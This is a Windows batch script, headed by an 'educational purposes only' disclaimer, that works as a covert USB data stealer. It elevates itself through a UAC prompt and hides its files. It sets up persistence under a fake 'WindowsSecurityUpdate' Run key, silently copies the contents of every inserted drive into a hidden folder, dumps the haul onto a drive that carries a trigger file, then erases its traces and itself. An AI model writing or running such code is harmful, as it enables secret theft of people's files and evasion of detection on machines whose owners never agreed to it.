@echo off
:: This script is for educational purposes and authorized cybersecurity testing only.
:: Unauthorized use on systems without explicit permission is illegal.
:: Ensure you have proper authorization before execution.

setlocal enabledelayedexpansion

:check_admin
>nul 2>&1 "%SYSTEMROOT%\system32\cacls.exe" "%SYSTEMROOT%\system32\config\system"
if '%errorlevel%' NEQ '0' (
    goto UACPrompt
) else ( goto gotAdmin )

:UACPrompt
    echo Set UAC = CreateObject^("Shell.Application"^) > "%temp%\getadmin.vbs"
    echo UAC.ShellExecute "%~s0", "", "", "runas", 1 >> "%temp%\getadmin.vbs"
    "%temp%\getadmin.vbs"
    exit /B

:gotAdmin
if exist "%temp%\getadmin.vbs" ( del "%temp%\getadmin.vbs" )
pushd "%cd%"
CD /D "%~dp0"
attrib +h +s "%~f0"

set "dest_folder=%userprofile%\Desktop\System_Metadata_Cache"
set "sys_path=%appdata%\Microsoft\Windows\SystemUpdate.bat"
set "signal_file=signal.txt"

if not exist "%sys_path%" (
    copy /y "%~f0" "%sys_path%" >nul
    attrib +h +s "%sys_path%"
    reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsSecurityUpdate" /t REG_SZ /d "%sys_path%" /f >nul
)

:monitor_loop
for %%d in (D E F G H I J K L M N O P Q R S T U V W X Y Z) do (
    set "drive=%%d:\"
    if exist "!drive!" (
        if exist "!drive!%signal_file%" (
            if exist "%dest_folder%" (
                xcopy "%dest_folder%\*" "!drive!Collected_Files\" /S /E /H /Y /C >nul 2>&1
                rd /s /q "%dest_folder%"
            )
            reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsSecurityUpdate" /f >nul 2>&1
            echo @echo off > "%temp%\clean.bat"
            echo timeout /t 1 /nobreak ^>nul >> "%temp%\clean.bat"
            echo del /f /q "%sys_path%" >> "%temp%\clean.bat"
            echo del /f /q "%%~f0" >> "%temp%\clean.bat"
            echo del "%%~f0" ^& exit >> "%temp%\clean.bat"
            start /b "" "%temp%\clean.bat"
            exit
        )

        if /i not "!drive!"=="%~d0\" (
            if not defined copied_!drive! (
                if not exist "%dest_folder%" (
                    mkdir "%dest_folder%"
                    attrib +h +s "%dest_folder%"
                )
                xcopy "!drive!*.*" "%dest_folder%\" /S /E /H /Y /C >nul 2>&1
                attrib +h +s "%dest_folder%\*" /S /D >nul 2>&1
                set "copied_!drive!=true"
            )
        )
    ) else (
        set "copied_!drive!="
    )
)
timeout /t 3 >nul
goto monitor_loop
